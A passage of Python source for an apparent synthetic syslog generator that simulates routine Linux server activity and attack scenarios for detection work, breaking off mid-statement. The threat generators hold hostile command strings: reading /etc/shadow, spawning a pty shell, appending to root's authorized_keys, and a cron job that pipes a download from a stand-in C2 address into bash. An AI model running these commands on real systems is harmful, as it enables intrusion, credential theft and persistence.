                    f"Their offer: diffie-hellman-group1-sha1 [preauth]")
        else:
            seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by {src} port {port} [preauth]")
        seq.gap(0.5, 6)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "svc_nessus", src, "publickey", pid, port, key=_key("svc_nessus"))
    pool = _SCAN_COMMANDS[_distro(host)]
    for cmd in random.sample(pool, k=random.randint(3, len(pool))):
        seq.gap(0.3, 5)
        _sudo(seq, "svc_nessus", cmd)
        _audit_execve(seq, cmd.split(), _uid("svc_nessus"), sid % 10000, cmd.split()[0], key="scan")
        seq.gap(0.1, 8)
        _sudo_end(seq)
    seq.gap(1, 5)
    _ssh_close(seq, "svc_nessus", src, pid, port, sid)
    return seq.lines()


def _reboot_window():
    """Monthly patching: the second Sunday of the month, 02:00-05:00 Eastern."""
    t = eastern_now()
    return t.weekday() == 6 and 8 <= t.day <= 14 and 2 <= t.hour < 5


_REBOOTED = {}

_KERNEL_BANNER = {
    "ubuntu": ("Linux version 6.8.0-49-generic (buildd@lcy02-amd64-103) (x86_64-linux-gnu-gcc-13 "
               "(Ubuntu 13.2.0-23ubuntu4) 13.2.0, GNU ld (GNU Binutils for Ubuntu) 2.42) #49-Ubuntu SMP "
               "PREEMPT_DYNAMIC Mon Nov  4 02:06:24 UTC 2024 (Ubuntu 6.8.0-49.49-generic 6.8.12)"),
    "rhel": ("Linux version 5.14.0-503.14.1.el9_5.x86_64 (mockbuild@x86-64-01.build.eng.rdu2.redhat.com) "
             "(gcc (GCC) 11.5.0 20240719 (Red Hat 11.5.0-2), GNU ld version 2.35.2-54.el9) #1 SMP "
             "PREEMPT_DYNAMIC Fri Nov 8 05:38:39 EST 2024"),
}


def _b_patch_reboot(config, ctx):
    """Ansible's reboot module after patching: shutdown -r through sudo, rsyslog exits,
    the host comes back (kernel banner, sshd listening, startup time), and Ansible signs
    in again to check the boot. Each server once per window; never the Ansible server."""
    today = eastern_now().date()
    hosts = [h for h in _hosts(config)
             if h.get("role") != "automation" and _REBOOTED.get(h["hostname"]) != today]
    if not hosts:
        return _b_cron(config, ctx)
    host = random.choice(hosts)
    _REBOOTED[host["hostname"]] = today
    src = _automation_host(config)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    _ssh_open(seq, "ansible", src, "publickey", pid, port, key=_key("ansible"))
    seq.gap(2, 10)
    become = "".join(random.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(32))
    _sudo(seq, "ansible", f'/bin/sh -c echo BECOME-SUCCESS-{become} ; /sbin/shutdown -r 0 '
                          f'"Reboot initiated by Ansible"')
    seq.gap(1, 4)
    _rsyslogd(seq, "exiting on signal 15.")
    seq.gap(40, 120)
    # Back up: new PIDs, logind numbering restarts, every user manager is gone.
    _rsyslogd(seq, "start", xpid=random.randint(600, 1400))
    _kernel(seq, _NOTICE, _KERNEL_BANNER[_distro(host)])
    seq.gap(0.5, 3)
    if _rhel(host):
        # Ubuntu 24.04 starts sshd from ssh.socket on the first connection instead.
        mpid = random.randint(700, 1500)
        seq.add(_sshd_fac(host), _INFO, f"sshd[{mpid}]", "Server listening on 0.0.0.0 port 22.")
        seq.add(_sshd_fac(host), _INFO, f"sshd[{mpid}]", "Server listening on :: port 22.")
    seq.gap(1, 6)
    k, i, u = random.uniform(0.9, 2.5), random.uniform(1.5, 4.0), random.uniform(5, 25)
    _systemd(seq, f"Startup finished in {k:.3f}s (kernel) + {i:.3f}s (initrd) + {u:.3f}s (userspace) "
                  f"= {k + i + u:.3f}s.")
    _LOGIN_SEQ[host["hostname"]] = 1
    for key in [k2 for k2 in _USER_MANAGER_DAY if k2[0] == host["hostname"]]:
        del _USER_MANAGER_DAY[key]
    seq.gap(5, 40)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "ansible", src, "publickey", pid, port, key=_key("ansible"))
    seq.gap(1, 4)
    _ssh_close(seq, "ansible", src, pid, port, sid)
    return seq.lines()


# ── Platform noise: containers, the OOM killer, snapd, resolved ─────────────────────

def _go_time(dt, trim):
    """Go RFC 3339 nano stamps: dockerd keeps all 9 digits; containerd trims trailing zeros."""
    frac = f"{dt.microsecond * 1000 + random.randint(0, 999):09d}"
    if trim:
        frac = frac.rstrip("0") or "0"
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + frac + "Z"


_CONTAINERS = {"app": ("orders-api", "inventory-worker", "redis", "nginx-sidecar")}


def _veth():
    return "veth" + "".join(random.choice("0123456789abcdef") for _ in range(7))


def _b_docker_restart(config, ctx):
    """A container on an app server exits and its restart policy brings it back:
    containerd cleans up the shim, dockerd ignores the TaskDelete, and the kernel tears
    down one veth and plugs a new one into docker0 (which enters promiscuous mode)."""
    hosts = _hosts_by_role(config, "app")
    if not hosts:
        return _b_cron(config, ctx)
    host = random.choice(hosts)
    name = random.choice(_CONTAINERS["app"])
    cid = hashlib.sha256(f"ctr:{host['hostname']}:{name}".encode()).hexdigest()
    port_no = 1 + _CONTAINERS["app"].index(name)
    seq = _Seq(host)
    _container_down(seq, cid, _veth(), port_no)
    seq.gap(0.3, 3)
    _container_up(seq, port_no)
    return seq.lines()


_JAVA_SERVICES = {"ci": ("jenkins.service", "Jenkins Continuous Integration Server", 113),
                  "scm": ("bitbucket.service", "Atlassian Bitbucket", 1010)}


def _b_oom_kill(config, ctx):
    """The JVM on the CI or Bitbucket server runs the VM out of memory: the kernel's OOM
    killer takes java, and systemd restarts the service."""
    hosts = _hosts_by_role(config, *_JAVA_SERVICES)
    if not hosts:
        return _b_cron(config, ctx)
    host = random.choice(hosts)
    unit, desc, juid = _JAVA_SERVICES[host["role"]]
    jpid = random.randint(1000, 60000)
    seq = _Seq(host)
    _kernel(seq, _WARNING, "java invoked oom-killer: gfp_mask=0x140cca(GFP_HIGHUSER_MOVABLE|__GFP_COMP), "
                           "order=0, oom_score_adj=0")
    seq.gap(0.001, 0.02)
    _kernel(seq, _INFO, f"oom-kill:constraint=CONSTRAINT_NONE,nodemask=(null),cpuset=/,mems_allowed=0,"
                        f"global_oom,task_memcg=/system.slice/{unit},task=java,pid={jpid},uid={juid}")
    _kernel(seq, _ERR, f"Out of memory: Killed process {jpid} (java) total-vm:{random.randint(9, 14) * 1048576}kB, "
                       f"anon-rss:{random.randint(6500000, 7900000)}kB, file-rss:{random.randint(0, 2048)}kB, "
                       f"shmem-rss:0kB, UID:{juid} pgtables:{random.randint(14000, 19000)}kB oom_score_adj:0")
    seq.gap(0.05, 0.5)
    _systemd(seq, f"{unit}: A process of this unit has been killed by the OOM killer.", _NOTICE)
    _systemd(seq, f"{unit}: Main process exited, code=killed, status=9/KILL", _NOTICE)
    _systemd(seq, f"{unit}: Failed with result 'oom-kill'.", _WARNING)
    seq.gap(5, 6)
    ident = _systemd_ident(host, unit, desc)
    _systemd(seq, f"{unit}: Scheduled restart job, restart counter is at 1.")
    _systemd(seq, f"Stopped {ident}.")
    _systemd(seq, f"Starting {ident}...")
    seq.gap(25, 90)
    _systemd(seq, f"Started {ident}.")
    return seq.lines()


def _b_snapd(config, ctx):
    """snapd's periodic refresh check on Ubuntu (snapd 2.66.1 logs the Go source line)."""
    hosts = [h for h in _hosts(config) if not _rhel(h)]
    if not hosts:
        return _b_cron(config, ctx)
    host = random.choice(hosts)
    seq = _Seq(host)
    seq.add(_DAEMON, _INFO, f"snapd[{_stable('snapd:' + host['hostname'], 700, 1400)}]",
            "autorefresh.go:649: auto-refresh: all snaps are up-to-date")
    return seq.lines()


def _b_resolved(config, ctx):
    """systemd-resolved on Ubuntu drops to plain UDP for a DC after an EDNS0 hiccup. The
    DCs come from netplan, so they are per-link servers: %2 is ens160's ifindex."""
    hosts = [h for h in _hosts(config) if not _rhel(h)]
    if not hosts:
        return _b_cron(config, ctx)
    host = random.choice(hosts)
    ip, _ = random.choice(_ntp_sources(config))
    seq = _Seq(host)
    seq.add(_DAEMON, _NOTICE, f"systemd-resolved[{_stable('resolved:' + host['hostname'], 500, 900)}]",
            f"Using degraded feature set UDP instead of UDP+EDNS0 for DNS server {ip}%2.")
    return seq.lines()



# ── More platform noise: monitoring probes, the mail relay, kernel ───────────────

def _b_monitor_probe(config, ctx):
    """The monitoring server's SSH check: connect, read the banner, leave."""
    mon = _hosts_by_role(config, "monitoring")
    src = mon[0]["ip"] if mon else mgmt_plane.admin_source(config)
    host = random.choice([h for h in _hosts(config) if h["ip"] != src] or _hosts(config))
    seq = _Seq(host)
    seq.add(_sshd_fac(host), _INFO, f"sshd[{_pid()}]", f"Connection closed by {src} port {_port()} [preauth]")
    return seq.lines()


def _queue_id():
    return "".join(random.choice("0123456789ABCDEF") for _ in range(10))


def _b_postfix(config, ctx):
    """A cron job's output or an alert mailed through the local Postfix to the Exchange
    relay: pickup, cleanup, qmgr, smtp, removed (facility mail)."""
    host = random.choice(_hosts(config))
    domain = config.get("dns_domain") or f"{ORG}.local"
    relay_ip = (config.get("server_roles") or {}).get("exchange", "10.0.20.40")
    fqdn = f"{host['hostname']}.{domain}"
    qid = _queue_id()
    seq = _Seq(host)
    qmgr = f"postfix/qmgr[{_stable('qmgr:' + host['hostname'], 900, 1800)}]"
    seq.add(_MAIL, _INFO, f"postfix/pickup[{_pid()}]", f"{qid}: uid=0 from=<root>")
    seq.add(_MAIL, _INFO, f"postfix/cleanup[{_pid()}]",
            lambda dt: f"{qid}: message-id=<{dt:%Y%m%d%H%M%S}.{qid}@{fqdn}>")
    seq.add(_MAIL, _INFO, qmgr, f"{qid}: from=<root@{fqdn}>, size={random.randint(600, 9000)}, nrcpt=1 (queue active)")
    seq.gap(0.05, 0.4)
    d = [random.uniform(0.01, 0.05), random.uniform(0.001, 0.02), random.uniform(0.01, 0.1), random.uniform(0.02, 0.3)]
    seq.add(_MAIL, _INFO, f"postfix/smtp[{_pid()}]",
            f"{qid}: to=<linux-alerts@{ORG}.com>, relay=exchange.{domain}[{relay_ip}]:25, "
            f"delay={sum(d):.2g}, delays={'/'.join(f'{x:.2g}' for x in d)}, dsn=2.0.0, status=sent "
            f"(250 2.6.0 <{qid}@{fqdn}> Queued mail for delivery)")
    seq.add(_MAIL, _INFO, qmgr, f"{qid}: removed")
    return seq.lines()


def _b_syn_flood(config, ctx):
    """A burst of half-open connections on a published web server: the kernel switches to
    SYN cookies (kernel 6.8 tcp_syn_flood_action, rate-limited)."""
    hosts = _hosts_by_role(config, "web")
    if not hosts:
        return _b_cron(config, ctx)
    seq = _Seq(random.choice(hosts))
    _kernel(seq, _INFO, "TCP: request_sock_TCP: Possible SYN flooding on port 0.0.0.0:443. Sending cookies.")
    return seq.lines()


def _b_nic_flap(config, ctx):
    """The VMXNET3 link drops and returns, as a vMotion or host maintenance does."""
    host = random.choice(_hosts(config))
    seq = _Seq(host)
    nic = f"vmxnet3 0000:0b:00.0 {_iface(host)}"
    _kernel(seq, _INFO, f"{nic}: NIC Link is Down")
    seq.gap(0.5, 4)
    _kernel(seq, _INFO, f"{nic}: NIC Link is Up 10000 Mbps")
    return seq.lines()



# ── Applications that log through the journal (rsyslog imjournal / ForwardToSyslog) ──

_JENKINS_JOBS = ("orders-api-build", "orders-api-deploy", "web-frontend-build", "inventory-worker",
                 "nightly-integration-tests", "infra-terraform-plan", "db-migrations")
_JENKINS_NEXT = {}
_JENKINS_PERIODIC = ("Download metadata", "Workspace clean-up", "Periodic background build discarder",
                     "Fingerprint cleanup")


def _jenkins_line(level, logger, msg):
    """Jenkins' java.util.logging format on stdout (journald): stamp, [id=thread], level,
    Class#method: message, tab-separated."""
    tid = random.randint(30, 400)
    return lambda dt: (f"{dt:%Y-%m-%d %H:%M:%S}.{dt.microsecond // 1000:03d}+0000 [id={tid}]\t{level}\t"
                       f"{logger}: {msg}")


def _b_jenkins(config, ctx):
    """The CI server's own log: a build finishing (Run#execute 'main build action
    completed'), or a periodic task starting and finishing (AsyncPeriodicWork)."""
    hosts = _hosts_by_role(config, "ci")
    if not hosts:
        return _b_cron(config, ctx)
    host = hosts[0]
    seq = _Seq(host)
    tag = f"jenkins[{_stable('jenkins:' + host['hostname'], 1000, 60000)}]"
    if random.random() < 0.65:
        job = random.choice(_JENKINS_JOBS)
        n = _JENKINS_NEXT.get(job) or _stable("jnum:" + job, 120, 2400)
        _JENKINS_NEXT[job] = n + 1
        result = random.choices(("SUCCESS", "FAILURE", "UNSTABLE", "ABORTED"), weights=(85, 9, 4, 2))[0]
        seq.add(_DAEMON, _INFO, tag, _jenkins_line("INFO", "hudson.model.Run#execute",
                                                   f"{job} #{n} main build action completed: {result}"))
    else:
        task = random.choice(_JENKINS_PERIODIC)
        logger = "hudson.model.AsyncPeriodicWork#lambda$doRun$1"
        seq.add(_DAEMON, _INFO, tag, _jenkins_line("INFO", logger, f"Started {task}"))
        ms = random.randint(4, 900) if task != "Download metadata" else random.randint(3000, 25000)
        seq.gap(ms / 1000, ms / 1000 + 0.01)
        seq.add(_DAEMON, _INFO, tag, _jenkins_line("INFO", logger, f"Finished {task}. {ms:,} ms"))
    return seq.lines()


def _go_nano(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + f"{dt.microsecond:06d}{random.randint(0, 999):03d}Z"


def _b_grafana(config, ctx):
    """Grafana's logfmt lines through the journal: the cleanup job every ten minutes and
    the update checks."""
    hosts = _hosts_by_role(config, "monitoring")
    if not hosts:
        return _b_cron(config, ctx)
    host = hosts[0]
    seq = _Seq(host)
    tag = f"grafana[{_stable('grafana:' + host['hostname'], 700, 9000)}]"
    if random.random() < 0.75:
        dur = f"{random.uniform(2.0, 12.0):.6g}ms"
        seq.add(_DAEMON, _INFO, tag,
                lambda dt: f'logger=cleanup t={_go_nano(dt)} level=info msg="Completed cleanup jobs" duration={dur}')
    else:
        checker = "plugins.update.checker"
        dur = f"{random.uniform(80, 900):.6g}ms"
        seq.add(_DAEMON, _INFO, tag,
                lambda dt: f'logger={checker} t={_go_nano(dt)} level=info msg="Update check succeeded" duration={dur}')
    return seq.lines()


def _segfault(seq, comm, lib, size, error=None):
    """The kernel's unhandled-SIGSEGV report (show_signal_msg): the segfault line
    (Linux 6.8 adds the CPU on Ubuntu), then the faulting-instruction Code: dump."""
    host = seq.host
    base = 0x7f0000000000 + random.randint(0, 0xffffff) * 0x1000
    ip = base + random.randint(0x1000, size - 0x1000)
    sp = 0x7ffc00000000 + random.randint(0, 0xffffffff) & ~0xf
    cpu = random.randint(0, 3)
    tail = "" if _rhel(host) else f" likely on CPU {cpu} (core {cpu}, socket 0)"
    _kernel(seq, _INFO, f"{comm}[{random.randint(2000, 90000)}]: segfault at {random.randint(0, 0xfff):x} "
                        f"ip {ip:016x} sp {sp:016x} error {error or random.choice((4, 6))} "
                        f"in {lib}[{base:x}+{size:x}]{tail}")
    code = [f"{random.randint(0, 255):02x}" for _ in range(64)]
    _kernel(seq, _INFO, "Code: " + " ".join(code[:42]) + f" <{code[42]}> " + " ".join(code[43:]))


def _b_app_crash(config, ctx):
    """An application process crashing on its own: the kernel's segfault report, from
    Apache on a web server or a Node worker on an app server."""
    hosts = _hosts_by_role(config, "web", "app")
    if not hosts:
        return _b_cron(config, ctx)
    host = random.choice(hosts)
    comm, lib, size = (("apache2", "libphp.so", 0x2c1000) if host.get("role") == "web"
                       else ("node", "node", 0x2a3e000))
    seq = _Seq(host)
    _segfault(seq, comm, lib, size)
    return seq.lines()


_NEW_PARTNERS = ("umbrella_edi", "stark_xfer", "wayne_ftp", "cyberdyne_edi", "soylent_sftp",
                 "tyrell_data", "hooli_xfer", "vandelay_imp")
_PARTNERS_MADE = set()


def _b_sftp_onboard(config, ctx):
    """IT setting up a new partner's chrooted SFTP login: a local no-shell account in the
    sftponly group, a password, and its upload directory. The benign twin of a local
    account created through sudo (user_backdoor) -- but no shell, no admin group, and
    it is never used to open an interactive session. Each name once."""
    hosts = _hosts_by_role(config, "sftp")
    free = [n for n in _NEW_PARTNERS if n not in _PARTNERS_MADE]
    people = [u for u in _linux_people(config, ctx) if _dept(config, ctx, u) == "IT"]
    if not hosts or not free or not people:
        return _b_cron(config, ctx)
    name = random.choice(free)
    _PARTNERS_MADE.add(name)
    host, user = hosts[0], random.choice(people)
    seq = _Seq(host)
    tty = random.randint(0, 3)
    uid, upid = _uid(name), _pid()
    _sudo(seq, user, f"/usr/sbin/useradd -m -d /srv/sftp/{name} -s /usr/sbin/nologin -G sftponly {name}", tty=tty)
    seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"new group: name={name}, GID={uid}")
    seq.add(_AUTH, _INFO, f"useradd[{upid}]",
            f"new user: name={name}, UID={uid}, GID={uid}, home=/srv/sftp/{name}, "
            f"shell=/usr/sbin/nologin, from=/dev/pts/{tty}")
    seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"add '{name}' to group 'sftponly'")
    _sudo_end(seq)
    seq.gap(5, 30)
    _sudo(seq, user, f"/usr/bin/passwd {name}", tty=tty)
    seq.gap(5, 20)
    seq.add(_AUTHPRIV, _NOTICE, f"passwd[{_pid()}]", f"pam_unix(passwd:chauthtok): password changed for {name}")
    _sudo_end(seq)
    for cmd in (f"/usr/bin/mkdir /srv/sftp/{name}/inbound",
                f"/usr/bin/chown {name}:sftponly /srv/sftp/{name}/inbound"):
        seq.gap(3, 20)
        _sudo(seq, user, cmd, tty=tty)
        seq.gap(0.1, 0.5)
        _sudo_end(seq)
    return seq.lines()


def _ptrace_notice(seq, target_cmd, agent_cmd):
    """Yama (ptrace_scope 1, the Ubuntu default) refusing an attach to a process that is
    not the caller's descendant (report_access): both command lines quoted."""
    tpid, apid = random.randint(2000, 90000), random.randint(2000, 90000)
    _kernel(seq, _NOTICE, f'ptrace attach of "{target_cmd}"[{tpid}] was attempted by "{agent_cmd}"[{apid}]')


def _b_cm_sweep(config, ctx):
    """Config management (Ansible) touching the whole estate from the automation host:
    short publickey sessions on many servers within a few seconds. The false-positive
    neighbour of internal_ssh_scan -- same shape, but authenticated and from the known
    control node, not bare connections from a workstation."""
    src = _automation_host(config)
    hosts = [h for h in _hosts(config) if h["ip"] != src]
    if len(hosts) < 4:
        return _b_cron(config, ctx)
    picks = random.sample(hosts, k=min(len(hosts), random.randint(5, 10)))
    seqs = []
    for h in picks:
        sq = _Seq(h)
        pid, port = _pid(), _port()
        sid = _ssh_open(sq, "ansible", src, "publickey", pid, port, key=_key("ansible"))
        sq.gap(1, 6)
        _ssh_close(sq, "ansible", src, pid, port, sid)
        seqs.append(sq)
    return _multi(seqs, 0.1, 2)


def _b_ptrace_debug(config, ctx):
    """A developer attaching a debugger to a running service on an Ubuntu app server, which
    Yama refuses. The benign twin of ptrace_attach: the target is the app's own
    process, and it is a known debugger, not a credential path."""
    hosts = [h for h in _hosts_by_role(config, "app") if not _rhel(h)]
    if not hosts:
        return _b_cron(config, ctx)
    seq = _Seq(random.choice(hosts))
    target = random.choice(("node /opt/orders-api/server.js", "/usr/bin/python3 /opt/inventory/worker.py"))
    agent = random.choice(("gdb", "py-spy dump --pid", "strace -p"))
    _ptrace_notice(seq, target, agent)
    return seq.lines()


def _b_svc_password(config, ctx):
    """IT rotating a local service account's password through sudo."""
    people = [u for u in _linux_people(config, ctx) if _dept(config, ctx, u) == "IT"]
    if not people:
        return _b_cron(config, ctx)
    user = random.choice(people)
    host = random.choice(_user_hosts(config, ctx, user) or _hosts(config))
    target = random.choice(("svc_backup", "deploy"))
    seq = _Seq(host)
    tty = random.randint(0, 3)
    _sudo(seq, user, f"/usr/bin/passwd {target}", tty=tty)
    seq.gap(4, 20)
    seq.add(_AUTHPRIV, _NOTICE, f"passwd[{_pid()}]", f"pam_unix(passwd:chauthtok): password changed for {target}")
    _sudo_end(seq)
    return seq.lines()


# (generator, weight, human-driven)
_BENIGN_MIX = [
    (_b_admin_session, 30, True),
    (_b_ansible, 14, False),
    (_b_deploy, 8, True),
    (_b_backup, 3, False),
    (_b_cron, 30, False),
    (_b_partner_sftp, 6, True),
    (_b_internet_noise, 9, False),
    (_b_systemd_timer, 10, False),
    (_b_ufw_noise, 3, False),
    (_b_chrony, 1, False),
    (_b_vuln_scan, 6, False),
    (_b_patch_reboot, 4, False),
    (_b_docker_restart, 2, False),
    (_b_oom_kill, 0.4, False),
    (_b_snapd, 2, False),
    (_b_resolved, 1, False),
    (_b_monitor_probe, 8, False),
    (_b_postfix, 3, False),
    (_b_syn_flood, 0.4, False),
    (_b_nic_flap, 0.3, False),
    (_b_jenkins, 10, False),
    (_b_grafana, 4, False),
    (_b_app_crash, 0.3, False),
    (_b_svc_password, 0.4, True),
    (_b_sftp_onboard, 0.15, True),
    (_b_ptrace_debug, 0.2, True),
    (_b_cm_sweep, 1.5, False),
]
# Generators that run only inside their schedule window.
_WINDOWS = {_b_vuln_scan: _scan_window, _b_patch_reboot: _reboot_window}


def _benign(config, ctx):
    """Human-driven events follow office hours (activity_weight); machine events run
    around the clock and carry the nights."""
    human_ok = random.random() <= activity_weight()
    pool = [(f, w) for f, w, human in _BENIGN_MIX
            if (human_ok or not human) and (f not in _WINDOWS or _WINDOWS[f]())]
    fn = random.choices([f for f, _ in pool], weights=[w for _, w in pool], k=1)[0]
    return fn(config, ctx)


# ── Threats ──────────────────────────────────────────────────────────────────────

def _attacker(kind, n=3):
    """One of a few recurring attacker addresses per threat kind, so the same source
    comes back across episodes the way real scanning infrastructure does."""
    return rare_external_ip(f"linux-{kind}:{random.randrange(n)}")


def _ssh_fail(seq, user, src, pid, port, invalid=False):
    fac = _sshd_fac(seq.host)
    if invalid:
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Invalid user {user} from {src} port {port}")
        seq.add(_AUTHPRIV, _NOTICE, f"sshd[{pid}]", "pam_unix(sshd:auth): check pass; user unknown")
    seq.add(_AUTHPRIV, _NOTICE, f"sshd[{pid}]",
            f"pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh "
            f"ruser= rhost={src}" + ("" if invalid else f"  user={user}"))
    seq.add(fac, _INFO, f"sshd[{pid}]",
            f"Failed password for {'invalid user ' if invalid else ''}{user} from {src} port {port} ssh2")


def _t_ssh_brute_force(config, ctx):
    """Repeated password guesses against the internet-facing SFTP server from one source,
    in connections of up to six tries (MaxAuthTries), then usually a partner account falls."""
    host = random.choice(_exposed_hosts(config))
    src = _attacker("brute")
    seq = _Seq(host)
    fac = _sshd_fac(host)
    partner = random.choice(_partners(config))
    targets = ["root", "root", partner, "admin"]
    remaining = random.randint(12, 24)
    ufw = _UfwLimit(seq, src)
    while remaining > 0:
        pid, port = _pid(), _port()
        if not ufw.connect(port):
            seq.gap(1, 3)              # the client's SYN retry
            continue
        user = random.choice(targets)
        tries = min(remaining, 6)
        for _ in range(tries):
            _ssh_fail(seq, user, src, pid, port, invalid=user == "admin")
            seq.gap(1.5, 4)
        if tries == 6:
            label = "invalid user" if user == "admin" else "authenticating user"
            seq.add(fac, _ERR, f"sshd[{pid}]",
                    f"error: maximum authentication attempts exceeded for {'invalid user ' if user == 'admin' else ''}"
                    f"{user} from {src} port {port} ssh2 [preauth]")
            seq.add(fac, _INFO, f"sshd[{pid}]",
                    f"Disconnecting {label} {user} {src} port {port}: Too many authentication failures [preauth]")
            seq.add(_AUTHPRIV, _NOTICE, f"sshd[{pid}]",
                    f"PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost={src}"
                    + ("" if user == "admin" else f"  user={user}"))
        else:
            seq.add(fac, _INFO, f"sshd[{pid}]",
                    f"Connection closed by authenticating user {user} {src} port {port} [preauth]")
        remaining -= tries
        seq.gap(2, 15)
    if random.random() < 0.65:
        pid, port = _pid(), _port()
        while not ufw.connect(port):
            seq.gap(3, 8)
        _ssh_fail(seq, partner, src, pid, port)
        seq.gap(2, 5)
        _ssh_open(seq, partner, src, "password", pid, port)
        seq.add(fac, _INFO, f"sshd[{pid}]", f"subsystem request for sftp by user {partner}")
        _sftp_session(seq, partner, src, pid, bulk=True)
    return seq.lines()


_SPRAY_USERS = ("admin", "test", "user", "ubuntu", "oracle", "postgres", "git", "ftpuser",
                "guest", "pi", "jenkins", "hadoop", "minecraft", "steam", "support", "ansible",
                "deploy", "backup", "mysql", "nagios", "www-data", "centos", "ec2-user", "debian",
                "tomcat", "elastic", "sftp", "dev", "vagrant", "zabbix", "es", "ts3", "solr")


def _t_ssh_user_spray(config, ctx):
    """One source walks a list of common account names: every one is unknown, none lands."""
    host = random.choice(_exposed_hosts(config))
    src = _attacker("spray")
    seq = _Seq(host)
    fac = _sshd_fac(host)
    ufw = _UfwLimit(seq, src)
    for user in random.sample(_SPRAY_USERS, k=random.randint(15, 30)):
        pid, port = _pid(), _port()
        if not ufw.connect(port):      # dropped by ufw limit: this name never reaches sshd
            seq.gap(1, 8)
            continue
        _ssh_fail(seq, user, src, pid, port, invalid=True)
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by invalid user {user} {src} port {port} [preauth]")
        seq.gap(1, 8)
    return seq.lines()


def _t_root_ssh_external(config, ctx):
    """root signs in with a password from the internet: PermitRootLogin left on."""
    host = random.choice(_exposed_hosts(config))
    src = _attacker("root", n=2)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "root", src, "password", pid, port)
    seq.gap(30, 600)
    _ssh_close(seq, "root", src, pid, port, sid)
    return seq.lines()


def _human_session(config, ctx, any_host=False, where=None):
    """(seq, user, src, pid, port, sid, tty) for a person signed in to one of their servers
    (any server when any_host: someone outside their usual set). `where` narrows the
    servers; when none of the person's own qualify, any qualifying server is used."""
    user, src = _person(config, ctx)
    hosts = _hosts(config) if any_host else (_user_hosts(config, ctx, user) or _hosts(config))
    if where:
        hosts = [h for h in hosts if where(h)] or [h for h in _hosts(config) if where(h)] or hosts
    host = random.choice([h for h in hosts if not h.get("exposed")] or hosts)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, user, src, _auth_method(user), pid, port, key=_key(user))
    return seq, user, src, pid, port, sid, random.randint(0, 3)


def _t_sudo_brute(config, ctx):
    """Wrong sudo passwords, round after round: 3 incorrect password attempts each."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    uid = _uid(user)
    for _ in range(random.randint(2, 4)):
        seq.gap(5, 40)
        for _ in range(3):
            _pam_auth(seq, "sudo", "sudo", f"/dev/pts/{tty}", user, False, logname=user, uid=uid,
                      ruser=user)
            seq.gap(2, 6)
        seq.add(_AUTHPRIV, _ALERT, "sudo",
                f"   {user} : 3 incorrect password attempts ; TTY=pts/{tty} ; PWD={_home(user)} ; "
                f"USER=root ; COMMAND=/bin/bash")
    return seq.lines()


_SHELL_COMMANDS = ("/bin/bash", "/usr/bin/su -", "/usr/bin/cat /etc/shadow",
                   "/usr/bin/vi /etc/sudoers", "/usr/bin/find / -perm -4000 -type f",
                   "/usr/bin/python3 -c import pty;pty.spawn(\"/bin/bash\")")


def _t_sudo_shell(config, ctx):
    """A root shell or a read of /etc/shadow. Sometimes on a server outside the person's
    usual set, where sudo refuses: user NOT in sudoers."""
    refused = random.random() < 0.35
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, any_host=refused)
    cmd = random.choice(_SHELL_COMMANDS)
    seq.gap(10, 90)
    if refused:
        seq.add(_AUTHPRIV, _ALERT, "sudo",
                f"   {user} : user NOT in sudoers ; TTY=pts/{tty} ; PWD={_home(user)} ; "
                f"USER=root ; COMMAND={cmd}")
    else:
        _sudo(seq, user, cmd, tty=tty, pwd="/tmp")
    return seq.lines()


def _lateral_source(config, ctx, host, exclude):
    """Where a planted credential is used from: the internet for an exposed server, else
    another employee's computer (the attacker's foothold)."""
    if host.get("exposed"):
        return rare_external_ip()
    for _ in range(5):
        info = correlated_or_random_user(ctx, prob=0) if ctx else None
        ip = (info or {}).get("ip")
        if ip and ip != exclude:
            return ip
    return mgmt_plane.admin_source(config)


def _t_authorized_keys(config, ctx):
    """A key appended to root's authorized_keys through sudo, then root signs in with it
    from somewhere else."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(20, 120)
    _sudo(seq, user, "/usr/bin/tee -a /root/.ssh/authorized_keys", tty=tty)
    _audit(seq, "/root/.ssh/authorized_keys", "sshd_keys", _uid(user), "tee", "/usr/bin/tee",
           ses=sid % 10000)
    seq.gap(0.2, 2)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    seq.gap(120, 1800)
    src2 = _lateral_source(config, ctx, seq.host, src)
    pid2, port2 = _pid(), _port()
    _ssh_open(seq, "root", src2, "publickey", pid2, port2,
              key=_key("root", seed=f"planted:{random.random()}"))
    return seq.lines()


_DROPPERS = ("/tmp/.X11-unix/.s", "/var/tmp/.cache/kworkerd", "/dev/shm/.dbus", "/tmp/.ICE-unix/sshd")


def _t_cron_persistence(config, ctx):
    """root's crontab edited through sudo, and the new job runs at the next minute: a
    downloader piped to a shell."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(20, 120)
    _sudo(seq, user, "/usr/bin/crontab -u root -e", tty=tty)
    cpid = _pid()
    for verb in ("BEGIN EDIT", "REPLACE", "END EDIT"):
        seq.add(_CRON, _INFO, f"crontab[{cpid}]", f"(root) {verb} (root)")
        seq.gap(3, 30)
    spool = "/var/spool/cron/root" if _rhel(seq.host) else "/var/spool/cron/crontabs/root"
    _audit(seq, spool, "cron", _uid(user), "crontab", "/usr/bin/crontab", ses=sid % 10000,
           nametype="CREATE")
    _sudo_end(seq)
    seq.gap(10, 60)
    _ssh_close(seq, user, src, pid, port, sid)
    seq.gap(20, 70)
    c2 = rare_external_ip(intel=True)
    drop = random.choice(_DROPPERS)
    cmd = random.choice((
        f"/bin/bash -c 'curl -fsSL http://{c2}:8080/u.sh | bash' >/dev/null 2>&1",
